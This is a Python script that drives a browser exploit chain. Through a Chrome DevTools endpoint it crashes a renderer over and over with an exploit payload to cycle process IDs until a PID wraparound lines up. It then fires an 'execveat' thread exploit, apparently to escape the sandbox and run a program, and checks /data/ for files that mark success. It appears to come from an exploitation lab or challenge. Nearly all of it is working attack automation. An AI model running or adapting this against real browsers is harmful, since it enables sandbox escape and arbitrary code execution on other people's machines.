import subprocess, re, time, json
def run(cmd, timeout=5):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json")
def launch():
    run('timeout 15 python3 work/launch_peter.py >/dev/null 2>&1', timeout=16)
    for _ in range(5):
        time.sleep(1)
        if cdp_alive(): return
def evalpid():
    out=run('timeout 4 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', timeout=5)
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
def outer_pids():
    out=run('timeout 15 node /tmp/get_outer_pids.mjs', timeout=16)
    try:
        return set(json.loads(out.strip().splitlines()[-1]))
    except Exception:
        return set()
def crash():
    run('timeout 1 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1', timeout=2)
    time.sleep(0.8)
def list_data():
    out=run("timeout 15 node /tmp/cdp_nav_html.mjs 'file:///data/'", timeout=16)
    try:
        d=json.loads(out)
        return re.findall(r'addRow\("([^"]+)"', d['html'])
    except Exception:
        return []
if not cdp_alive(): launch()
outer=outer_pids()
log=open('/tmp/align_boot.log','a')
max_seen=0
wrapped=False
for i in range(2000):
    if not cdp_alive(): launch()
    if i % 20 == 0:
        inner=evalpid()
        outer2=outer_pids()
        new=sorted(outer2-outer)
        if new:
            mn=min(new); mx=max(new)
            if mx > max_seen: max_seen=mx
            if max_seen > 30000 and mx < 2000:
                wrapped=True
            line=f"cycle {i} inner {inner} new_min {mn} new_max {mx} max_seen {max_seen} wrapped {wrapped}"
            print(line, flush=True); log.write(line+'\n'); log.flush()
            if wrapped and mn <= inner <= mn + 1000:
                line=f"ALIGN cycle {i} inner {inner} new_min {mn} new_max {mx}"
                print(line, flush=True); log.write(line+'\n'); log.flush()
                run('timeout 3 node work/cdp_eval.mjs "$(cat /tmp/exploit_execveat_thread.js)" >/dev/null 2>&1', timeout=4)
                time.sleep(2)
                if not cdp_alive(): launch()
                names=list_data()
                print('DATA', [n for n in names if n.startswith('x-') or n.startswith('r-')], flush=True)
                log.write('DATA '+str([n for n in names if n.startswith('x-') or n.startswith('r-')])+'\n'); log.flush()
                break
        outer=outer2
        launch()
    crash()
